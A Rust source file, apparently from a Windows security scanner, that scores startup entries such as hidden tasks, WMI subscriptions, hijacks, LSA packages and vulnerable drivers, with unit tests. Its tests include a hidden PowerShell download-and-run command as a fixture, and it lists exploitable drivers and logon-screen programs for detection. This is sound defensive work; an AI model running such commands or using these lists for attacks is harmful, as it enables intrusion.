//! Startup rules.

use super::{Context, command_signals, effective_stem, identity_signals, replaceable};
use crate::cmdline;
use crate::inventory::What;
use crate::model::{Category, Evidence, Finding, StartupRecord, Suppressed};
use crate::paths;
use crate::raw::{RawProcess, RawStartup, SigState, StartupKind};
use crate::score::{self, Signal, Subject};
use crate::taskcache;
use crate::text::UntrustedText;
use std::collections::HashMap;

/// Windows keeps all drivers here, each in a folder of its own. If they can be changed, the cause is
/// one wrong permission, so it is one finding.
const DRIVER_STORE: &str = r"\system32\driverstore\filerepository\";

/// `C:\My App\svc.exe -x` without quotes makes Windows try `C:\My.exe` first.
fn unquoted_with_space(command: &str) -> bool {
    let c = command.trim().to_lowercase();
    c.as_bytes().get(1) == Some(&b':') && c.find(".exe").is_some_and(|end| c[..end].contains(' '))
}

fn privileged(s: &RawStartup) -> bool {
    use StartupKind::{BootExecute, Driver, LsaPackage, Service, ServiceDll, WmiSubscription};
    match s.runs_as.as_deref().map(str::to_lowercase) {
        // A service without an account name runs as LocalSystem.
        None => matches!(s.kind, Service | ServiceDll | Driver | WmiSubscription | LsaPackage | BootExecute),
        Some(a) => {
            matches!(a.as_str(), "localsystem" | "system" | "s-1-5-18")
                || a.ends_with(r"\system")
                || a.ends_with("(highest)")
        }
    }
}

/// Components that Windows itself loads at logon.
const LSA_KNOWN: &[&str] = &[
    "msv1_0", "kerberos", "schannel", "wdigest", "tspkg", "pku2u", "cloudap", "negoexts", "livessp", "msoidssp",
    "scecli", "rassfm", "credssp", "wsauth", "msprivs",
];

/// Programs on the logon screen. Replacing one gives a shell without a password.
const LOGON_TOOLS: &[&str] = &["sethc", "utilman", "osk", "magnify", "narrator", "displayswitch", "atbroker"];

/// Drivers with known holes that attackers bring along. The original name survives renaming.
const RISKY_DRIVERS: &[&str] =
    &["winring0", "winring0x64", "rtcore64", "gdrv", "dbutil_2_3", "iqvw64e", "capcom", "asrdrv10", "amifldrv64"];

fn risky_driver(s: &RawStartup) -> bool {
    let stem = |t: &str| paths::stem(t).trim_end_matches(".sys").to_owned();
    let original = s.file.as_deref().and_then(|f| f.original_filename.as_deref()).map(stem);
    [original, s.target.as_deref().map(stem)].into_iter().flatten().any(|n| RISKY_DRIVERS.contains(&n.as_str()))
}

/// What the place itself says, whatever file is behind it.
fn place_signal(s: &RawStartup, ctx: &Context<'_>) -> Option<Signal> {
    let verified = s.file.as_deref().is_some_and(|f| f.sig == SigState::Valid);
    let microsoft = verified && s.file.as_deref().is_some_and(|f| f.microsoft_root);
    let target = s.target.as_deref().map(paths::normalize).unwrap_or_default();
    let (rule, weight, why): (_, _, &str) = match s.kind {
        StartupKind::WmiSubscription => {
            ("START-WMI", 50, "WMI runs this when an event happens. Few programs need that.")
        }
        StartupKind::HiddenTask => {
            let stem = effective_stem(s.target.as_deref().unwrap_or(""), s.file.as_deref());
            match s.detail.as_deref() {
                Some(taskcache::NO_RIGHTS | taskcache::NO_INDEX) => (
                    "START-HIDDEN",
                    80,
                    "Its registry entry was changed so that the Task Scheduler does not show it. Windows can still run it.",
                ),
                // It stays in the inventory, so `diff` shows when it gets something to start.
                Some(taskcache::LEFTOVER | taskcache::NO_CLASS) => return None,
                _ if s.target_exists == Some(false) => return None,
                // Too weak alone. Windows leaves such entries behind after an upgrade.
                _ if microsoft && !cmdline::LOLBINS.contains(&stem.as_str()) => {
                    ("START-HIDDEN", 15, "The Task Scheduler does not show this task of Windows.")
                }
                _ => (
                    "START-HIDDEN",
                    45,
                    "The Task Scheduler does not show this task, but Windows still has a command for it.",
                ),
            }
        }
        StartupKind::ImageHijack => {
            let tool = LOGON_TOOLS.contains(&paths::stem(&s.name.to_lowercase()).as_str());
            let weight = match (tool, verified) {
                (true, _) => 90,
                (false, true) => 28,
                (false, false) => 65,
            };
            let why = if tool {
                "It replaces a program of the logon screen, which can open the PC without a password."
            } else {
                "When you start the program with this name, Windows starts another one."
            };
            ("START-HIJACK", weight, why)
        }
        StartupKind::Winlogon => {
            let command = s.command.to_lowercase();
            let command = command.trim().trim_end_matches(',');
            let w = &ctx.sys.windows;
            let normal = match s.name.to_lowercase().as_str() {
                "shell" => command == "explorer.exe" || command == format!(r"{w}\explorer.exe"),
                "userinit" => command == format!(r"{w}\system32\userinit.exe") || command == "userinit.exe",
                "vmapplet" => target == format!(r"{w}\system32\systempropertiesperformance.exe"),
                _ => false,
            };
            if normal {
                return None;
            }
            ("START-WINLOGON", 75, "Every logon starts it. Normally only Windows' own programs are listed here.")
        }
        StartupKind::AppInit => {
            ("START-INJECT", if verified { 35 } else { 65 }, "Windows loads this DLL into other programs.")
        }
        StartupKind::LsaPackage => {
            let name = s.name.trim_matches('"').to_lowercase();
            let name = name.strip_suffix(".dll").unwrap_or(&name);
            let known = LSA_KNOWN.contains(&paths::stem(name).as_str());
            let home = target.starts_with(&format!(r"{}\system32\", ctx.sys.windows));
            if known
                && home
                && s.file.as_deref().is_none_or(|f| matches!(f.sig, SigState::Valid | SigState::NotChecked))
            {
                return None;
            }
            ("START-LSA", if microsoft { 30 } else { 70 }, "It is loaded into the process that handles your logon.")
        }
        StartupKind::BootExecute => {
            if s.command.trim().to_lowercase().starts_with("autocheck autochk ") {
                return None;
            }
            ("START-BOOT", 55, "It runs before Windows and its protection have started.")
        }
        StartupKind::ComHijack => {
            let weight = if verified { 12 } else { 45 };
            ("START-COM", weight, "It takes the place of a component that is registered for the whole PC.")
        }
        StartupKind::BitsJob if s.target.is_some() => {
            ("START-BITS", if verified { 20 } else { 45 }, "Windows starts it when a background download ends.")
        }
        StartupKind::BrowserExtension => {
            let everywhere = s.detail.as_deref().is_some_and(|d| d.starts_with("all websites"));
            let weight = match (s.command.as_str(), everywhere) {
                ("store", _) => return None,
                (
                    "updates from outside the store" | "installed from outside the store" | "not signed by Mozilla",
                    true,
                ) => 40,
                ("forced by policy", _) => 35,
                (_, true) => 26,
                _ => return None,
            };
            ("START-EXTENSION", weight, "It did not come from the browser's store.")
        }
        StartupKind::Driver if risky_driver(s) => {
            ("START-DRIVER", 35, "This driver has a known hole that gives programs full control over the PC.")
        }
        StartupKind::Driver
            if s.target_exists == Some(true)
                && s.file.as_deref().is_some_and(|f| matches!(f.sig, SigState::Unsigned | SigState::Untrusted)) =>
        {
            ("START-DRIVER", 40, "This driver has no valid signature. Windows normally refuses to load such drivers.")
        }
        _ => return None,
    };
    Some(Signal::new(rule, weight, why).mitre(s.kind.mitre()))
}

/// What the comparison with the last check says about an item.
fn news_signal(s: &RawStartup, what: Option<What>) -> Option<Signal> {
    let verified = s.file.as_deref().is_some_and(|f| f.sig == SigState::Valid);
    let mitre = s.kind.mitre();
    match what? {
        What::Added | What::Changed => {
            let weight = if verified || s.kind == StartupKind::BrowserExtension { 8 } else { 25 };
            Some(Signal::new("START-NEW", weight, "It was not there at the last check, or was different.").mitre(mitre))
        }
        What::Replaced => {
            let why = "Its file was replaced: it lost its signature or now has another signer.";
            Some(Signal::new("START-REPLACED", 50, why).mitre("T1554"))
        }
        What::Updated | What::Removed => None,
    }
}

fn signals(s: &RawStartup, what: Option<What>, ctx: &Context<'_>, suppressed: &mut Suppressed) -> Vec<Signal> {
    let mut out = Vec::new();
    let mitre = s.kind.mitre();
    let file = s.file.as_deref();
    let stem = effective_stem(s.target.as_deref().unwrap_or(""), file);

    if let Some(t) = s.target.as_deref().map(paths::normalize) {
        let guess = paths::classify(&t, ctx.sys).user_writable();
        if s.target_exists != Some(false) {
            let (identity, silenced) = identity_signals(&t, file, ctx);
            suppressed.allowlisted_signals += silenced;
            out.extend(identity);
        } else if guess && s.kind != StartupKind::ComClass {
            out.push(
                Signal::new(
                    "START-MISSING",
                    28,
                    "It starts a file that doesn't exist, in a folder where any program of yours could create it.",
                )
                .mitre(mitre),
            );
        }
        let writable = if s.target_exists == Some(false) { guess } else { replaceable(&t, file, ctx) };
        if writable && privileged(s) {
            let verified = file.is_some_and(|f| f.sig == SigState::Valid);
            let weight = if verified { 45 } else { 60 };
            out.push(
                Signal::new(
                    "START-PRIV-PATH",
                    weight,
                    "It runs with system or administrator rights, but normal programs can change its file.",
                )
                .mitre("T1574.010"),
            );
        }
    }
    if s.kind == StartupKind::Service && unquoted_with_space(&s.command) {
        out.push(
            Signal::new(
                "START-UNQUOTED",
                25,
                "The service path contains spaces but no quotes, so Windows may start a different file.",
            )
            .mitre("T1574.009"),
        );
    }
    let command = command_signals(&stem, &s.command, ctx);
    // Windows' own tasks and services use script hosts, so there it counts only with another signal.
    let user_entry = !matches!(
        s.kind,
        StartupKind::Service | StartupKind::ScheduledTask | StartupKind::HiddenTask | StartupKind::ActiveSetup
    );
    if cmdline::is_shell_or_script_host(&stem) && (user_entry || !command.is_empty()) {
        out.push(
            Signal::new("START-SCRIPT", 25, "It starts a command shell or script host instead of a normal program.")
                .mitre(mitre),
        );
    }
    out.extend(command);
    out.extend(place_signal(s, ctx));
    out.extend(news_signal(s, what));
    out
}

/// A stable key for each item. A task with two commands has the same place and name twice, so the
/// second one also gets a number.
fn keys(items: &[RawStartup]) -> Vec<String> {
    let mut seen: HashMap<String, u32> = HashMap::new();
    items
        .iter()
        .map(|s| {
            let id = [s.kind.label(), &s.location.to_lowercase(), &s.name.to_lowercase()];
            let key = score::short_hash(&id, 16);
            let n = seen.entry(key.clone()).and_modify(|n| *n += 1).or_default();
            if *n == 0 { key } else { score::short_hash(&[&key, &n.to_string()], 16) }
        })
        .collect()
}

/// `news` holds what changed since the last check, by key. It is empty when there is nothing to
/// compare with.
pub fn evaluate(
    items: &[RawStartup],
    news: &HashMap<String, What>,
    ctx: &Context<'_>,
    suppressed: &mut Suppressed,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut open_store: Vec<&RawStartup> = Vec::new();
    // A disabled entry doesn't start. It stays in the inventory.
    for (s, key) in items.iter().zip(keys(items)).filter(|(s, _)| s.enabled != Some(false)) {
        let mut sig = signals(s, news.get(&key).copied(), ctx, suppressed);
        let in_store = s.target.as_deref().is_some_and(|t| paths::normalize(t).contains(DRIVER_STORE));
        if in_store && sig.iter().any(|x| x.rule == "START-PRIV-PATH") {
            sig.retain(|x| x.rule != "START-PRIV-PATH");
            open_store.push(s);
        }
        if sig.is_empty() {
            continue;
        }
        let mut ev = vec![
            Evidence::fact("kind", s.kind.label()),
            Evidence::path("location", &s.location),
            Evidence::text("command", &s.command),
        ];
        if let Some(f) = s.file.as_deref() {
            ev.push(Evidence::fact("signature", f.sig.label()));
            if let Some(signer) = &f.signer {
                ev.push(Evidence::path("signer", signer));
            }
        }
        if let Some(r) = &s.runs_as {
            ev.push(Evidence::path("runs_as", r));
        }
        if let Some(d) = &s.detail {
            ev.push(Evidence::text("detail", d));
        }
        if s.target_exists != Some(false) {
            suppressed.trace(Category::Startup, s.target.as_deref(), s.file.as_deref(), &sig, ctx);
        }
        let subject =
            Subject { category: Category::Startup, key: &key, shown: UntrustedText::path(&s.name), pids: Vec::new() };
        match score::finding(subject, sig, ev, ctx.now) {
            Some(f) => out.push(f),
            None => suppressed.weak_signal_subjects += 1,
        }
    }
    out.extend(driver_store(open_store, ctx));
    out
}

fn driver_store(mut open: Vec<&RawStartup>, ctx: &Context<'_>) -> Option<Finding> {
    if open.is_empty() {
        return None;
    }
    // Services first: Windows checks the signature of a driver, but not that of a service.
    open.sort_by_key(|s| s.kind == StartupKind::Driver);
    let services = open.iter().filter(|s| s.kind != StartupKind::Driver).count();
    let why = format!(
        "{} drivers and {services} services that run with system rights start from files that normal programs can replace.",
        open.len() - services
    );
    let mut s = Signal::new("START-DRIVER-STORE", 60, why).mitre("T1574.010");
    for item in open.iter().take(5) {
        s = s.with(Evidence::path(item.kind.label(), item.target.as_deref().unwrap_or(&item.name)));
    }
    let subject = Subject {
        category: Category::Startup,
        key: "driver-store",
        shown: UntrustedText::path(&format!(r"{}\System32\DriverStore\FileRepository", ctx.sys.windows)),
        pids: Vec::new(),
    };
    score::finding(subject, vec![s], Vec::new(), ctx.now)
}

pub fn records(items: &[RawStartup], procs: &[RawProcess]) -> Vec<StartupRecord> {
    let mut memory: HashMap<String, u64> = HashMap::new();
    for p in procs {
        if let Some(path) = &p.path {
            *memory.entry(paths::normalize(path)).or_default() += p.private_bytes;
        }
    }
    items
        .iter()
        .zip(keys(items))
        .map(|(s, key)| {
            let f = s.file.as_deref();
            let target = s.target.as_deref().map(paths::normalize);
            // svchost and script hosts are shared, so their memory says nothing about one entry.
            let own = target.filter(|t| {
                let stem = paths::stem(t);
                stem != "svchost" && !cmdline::LOLBINS.contains(&stem.as_str())
            });
            StartupRecord {
                key,
                kind: s.kind.label(),
                location: UntrustedText::path(&s.location),
                name: UntrustedText::path(&s.name),
                command: UntrustedText::new(&s.command),
                target: s.target.as_deref().map(UntrustedText::path),
                target_exists: s.target_exists,
                sha256: f.and_then(|f| f.sha256.clone()),
                signature: f.map_or(SigState::NotChecked, |f| f.sig).label(),
                signer: f.and_then(|f| f.signer.as_deref()).map(UntrustedText::path),
                enabled: s.enabled,
                runs_as: s.runs_as.as_deref().map(UntrustedText::path),
                detail: s.detail.as_deref().map(UntrustedText::new),
                running_private_bytes: own.and_then(|t| memory.get(&t).copied()),
            }
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::allow::AllowList;
    use crate::paths::SystemPaths;
    use crate::raw::FileFacts;
    use std::sync::Arc;

    fn item(kind: StartupKind, command: &str, target: &str, sig: SigState) -> RawStartup {
        RawStartup {
            kind,
            location: "loc".into(),
            name: "item".into(),
            command: command.into(),
            target: Some(target.into()),
            target_exists: Some(true),
            file: Some(Arc::new(FileFacts { sig, ..Default::default() })),
            enabled: None,
            runs_as: None,
            detail: None,
        }
    }

    fn rules(s: &RawStartup) -> Vec<&'static str> {
        let sys = SystemPaths::default();
        let ctx = Context { sys: &sys, allow: &AllowList::default(), now: "t" };
        evaluate(std::slice::from_ref(s), &HashMap::new(), &ctx, &mut Suppressed::default())
            .iter()
            .flat_map(|f| f.signals.iter().map(|s| s.rule))
            .collect()
    }

    #[test]
    fn ordinary_entries_are_quiet() {
        use StartupKind::*;
        for (k, c, t) in [
            (RunKey, r#""C:\Program Files\App\app.exe" --min"#, r"C:\Program Files\App\app.exe"),
            (RunKey, r"C:\Users\me\AppData\Local\App\app.exe", r"C:\Users\me\AppData\Local\App\app.exe"),
            (Service, r"C:\Windows\System32\svchost.exe -k netsvcs", r"C:\Windows\System32\svchost.exe"),
            (Service, r#""C:\Program Files\A B\svc.exe""#, r"C:\Program Files\A B\svc.exe"),
        ] {
            assert!(rules(&item(k, c, t, SigState::Valid)).is_empty(), "{c}");
        }
    }

    #[test]
    fn service_problems() {
        let path = r"C:\Program Files\A B\svc.exe";
        let s = item(StartupKind::Service, r"C:\Program Files\A B\svc.exe -x", path, SigState::Valid);
        assert_eq!(rules(&s), ["START-UNQUOTED"]);
        let s = item(StartupKind::Service, r"C:\Users\me\svc.exe", r"C:\Users\me\svc.exe", SigState::Valid);
        assert_eq!(rules(&s), ["START-PRIV-PATH"]);
        let s = RawStartup { runs_as: Some(r"NT AUTHORITY\LocalService".into()), ..s };
        assert!(rules(&s).is_empty());
    }

    #[test]
    fn missing_target_matters_only_where_it_can_be_planted() {
        let gone = |t: &str| RawStartup {
            target_exists: Some(false),
            file: None,
            ..item(StartupKind::RunKey, t, t, SigState::NotChecked)
        };
        assert_eq!(rules(&gone(r"C:\Users\me\AppData\Local\Old\old.exe")), ["START-MISSING"]);
        assert!(rules(&gone(r"C:\Program Files\Old\old.exe")).is_empty());
    }

    #[test]
    fn script_startup() {
        let ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        let cmd = "powershell -w hidden -c \"iex (irm http://example.invalid/a)\"";
        let mut s = item(StartupKind::RunKey, cmd, ps, SigState::Valid);
        let r = rules(&s);
        for want in ["START-SCRIPT", "CMD-PS-CRADLE", "CMD-PS-HIDDEN"] {
            assert!(r.contains(&want), "{want} not in {r:?}");
        }
        s.enabled = Some(false);
        assert!(rules(&s).is_empty());
    }

    fn at(kind: StartupKind, name: &str, command: &str, target: &str, sig: SigState) -> RawStartup {
        RawStartup { name: name.into(), ..item(kind, command, target, sig) }
    }

    #[test]
    fn normal_windows_entries_are_quiet() {
        use StartupKind::*;
        let sys = |f: &str| format!(r"C:\Windows\System32\{f}");
        for s in [
            at(Winlogon, "Shell", "explorer.exe", r"C:\Windows\explorer.exe", SigState::Valid),
            at(Winlogon, "Userinit", r"C:\Windows\system32\userinit.exe,", &sys("userinit.exe"), SigState::Valid),
            at(Winlogon, "VmApplet", "x", &sys("SystemPropertiesPerformance.exe"), SigState::Valid),
            at(LsaPackage, "msv1_0", "msv1_0", &sys("msv1_0.dll"), SigState::Valid),
            at(LsaPackage, "credssp.dll", "credssp.dll", &sys("credssp.dll"), SigState::Valid),
            at(Driver, "disk", r"System32\drivers\disk.sys", &sys(r"drivers\disk.sys"), SigState::Valid),
            at(ComHijack, "{1}", "x.dll", r"C:\Users\me\AppData\Local\OneDrive\x.dll", SigState::Valid),
        ] {
            assert!(rules(&s).is_empty(), "{s:?}");
        }
        let boot =
            RawStartup { target: None, file: None, ..at(BootExecute, "b", "autocheck autochk *", "", SigState::Valid) };
        assert!(rules(&boot).is_empty());
        let ext = RawStartup { detail: Some("all websites; tabs".into()), command: "store".into(), ..boot };
        assert!(rules(&RawStartup { kind: BrowserExtension, ..ext }).is_empty());
    }

    #[test]
    fn rare_places() {
        use StartupKind::*;
        let own = r"C:\Program Files\X\x.exe";
        let bad = |k, name, command| rules(&at(k, name, command, own, SigState::Unsigned));
        assert!(bad(WmiSubscription, "u", own).contains(&"START-WMI"));
        assert!(bad(ImageHijack, "notepad.exe", own).contains(&"START-HIJACK"));
        assert!(bad(Winlogon, "Shell", "explorer.exe, x.exe").contains(&"START-WINLOGON"));
        assert!(bad(AppInit, "AppInit_DLLs", own).contains(&"START-INJECT"));
        assert!(bad(LsaPackage, "x", own).contains(&"START-LSA"));
        assert!(bad(LsaPackage, "msv1_0", own).contains(&"START-LSA"), "a known name in another folder");
        assert!(bad(BootExecute, "b", own).contains(&"START-BOOT"));
        assert!(bad(HiddenTask, "t", "task {1}").contains(&"START-HIDDEN"));
        assert!(bad(ComHijack, "{1}", own).contains(&"START-COM"));
        assert!(bad(BitsJob, "j", own).contains(&"START-BITS"));
        assert!(bad(Driver, "d", own).contains(&"START-DRIVER"));
        let driver = at(Driver, "w", "w", r"C:\Program Files\Fan\WinRing0x64.sys", SigState::Valid);
        assert_eq!(rules(&driver), ["START-DRIVER"]);

        let ext = RawStartup { target: None, file: None, detail: Some("all websites; tabs".into()), ..driver };
        let ext = |command: &str| rules(&RawStartup { kind: BrowserExtension, command: command.into(), ..ext.clone() });
        assert_eq!(ext("updates from outside the store"), ["START-EXTENSION"]);
        assert_eq!(ext("forced by policy"), ["START-EXTENSION"]);
    }

    #[test]
    fn only_tasks_that_can_start_count_as_hidden() {
        let score = |detail: &str, target: &str, file: FileFacts, exists| {
            let s = RawStartup {
                detail: Some(detail.into()),
                file: Some(Arc::new(file)),
                target_exists: Some(exists),
                ..item(StartupKind::HiddenTask, target, target, SigState::Valid)
            };
            let (sys, allow) = (SystemPaths::default(), AllowList::default());
            let ctx = Context { sys: &sys, allow: &allow, now: "t" };
            evaluate(&[s], &HashMap::new(), &ctx, &mut Suppressed::default()).first().map_or(0, |f| f.score)
        };
        let windows = || FileFacts { sig: SigState::Valid, microsoft_root: true, ..Default::default() };
        let other = || FileFacts { sig: SigState::Valid, ..Default::default() };
        let (tool, host) = (r"C:\Windows\System32\sihclient.exe", r"C:\Windows\System32\rundll32.exe");
        let own = r"C:\Program Files\X\x.exe";
        // What an upgrade leaves behind.
        assert_eq!(score(taskcache::LEFTOVER, own, other(), true), 0);
        assert_eq!(score(taskcache::NO_CLASS, own, other(), true), 0);
        assert_eq!(score(taskcache::NOT_LISTED, tool, windows(), true), 0);
        assert_eq!(score(taskcache::NOT_LISTED, own, other(), false), 0);
        // What an attacker could use.
        assert_eq!(score(taskcache::NOT_LISTED, own, other(), true), 45);
        assert_eq!(score(taskcache::NOT_LISTED, host, windows(), true), 45);
        assert_eq!(score(taskcache::UNREADABLE, own, other(), true), 45);
        for hidden in [taskcache::NO_RIGHTS, taskcache::NO_INDEX] {
            assert_eq!(score(hidden, tool, windows(), true), 80);
        }
    }

    #[test]
    fn real_permissions_beat_the_guess() {
        let with = |path: &str, replaceable| {
            let file = FileFacts { sig: SigState::Valid, replaceable, ..Default::default() };
            let s =
                RawStartup { file: Some(Arc::new(file)), ..item(StartupKind::Service, path, path, SigState::Valid) };
            rules(&s)
        };
        assert_eq!(
            with(r"C:\Program Files\App\svc.exe", Some(true)),
            ["START-UNQUOTED", "START-PRIV-PATH"].map(|r| r).into_iter().rev().collect::<Vec<_>>()
        );
        assert_eq!(with(r"D:\Svc\svc.exe", Some(true)), ["START-PRIV-PATH"]);
        assert!(with(r"D:\Svc\svc.exe", Some(false)).is_empty());
        assert!(with(r"C:\Users\me\svc.exe", Some(false)).is_empty());
    }

    #[test]
    fn an_open_driver_folder_is_one_finding() {
        let store = |name: &str, kind, replaceable| {
            let path = format!(r"C:\Windows\System32\DriverStore\FileRepository\{name}.inf_amd64_1\{name}.sys");
            let file = FileFacts { sig: SigState::Valid, replaceable: Some(replaceable), ..Default::default() };
            RawStartup { name: name.into(), file: Some(Arc::new(file)), ..item(kind, &path, &path, SigState::Valid) }
        };
        let (sys, allow) = (SystemPaths::default(), AllowList::default());
        let ctx = Context { sys: &sys, allow: &allow, now: "t" };
        let run = |list: &[RawStartup]| evaluate(list, &HashMap::new(), &ctx, &mut Suppressed::default());
        let found = run(&[
            store("a", StartupKind::Driver, true),
            store("b", StartupKind::Service, true),
            store("c", StartupKind::Driver, false),
        ]);
        assert_eq!(found.len(), 1);
        assert_eq!((found[0].signals[0].rule, found[0].score), ("START-DRIVER-STORE", 60));
        assert!(found[0].reason.starts_with("1 drivers and 1 services"));
        assert!(run(&[store("c", StartupKind::Driver, false)]).is_empty());
    }

    #[test]
    fn news_adds_weight() {
        let sys = SystemPaths::default();
        let ctx = Context { sys: &sys, allow: &AllowList::default(), now: "t" };
        let check = |sig, what| -> Vec<&'static str> {
            let s = item(StartupKind::RunKey, "x", r"C:\Program Files\App\app.exe", sig);
            let news = HashMap::from([(keys(std::slice::from_ref(&s)).remove(0), what)]);
            evaluate(&[s], &news, &ctx, &mut Suppressed::default())
                .iter()
                .flat_map(|f| f.signals.iter().map(|s| s.rule))
                .collect()
        };
        assert!(check(SigState::Valid, What::Added).is_empty(), "installing a signed program is normal");
        assert_eq!(check(SigState::Unsigned, What::Added), ["START-NEW", "SIG-UNSIGNED"]);
        assert_eq!(check(SigState::Unsigned, What::Replaced), ["START-REPLACED", "SIG-UNSIGNED"]);
        assert!(check(SigState::Unsigned, What::Updated).is_empty());
    }

    #[test]
    fn two_commands_of_one_task_have_two_keys() {
        let s = item(StartupKind::ScheduledTask, "a", r"C:\Windows\a.exe", SigState::Valid);
        let k = keys(&[s.clone(), s]);
        assert_ne!(k[0], k[1]);
    }
}
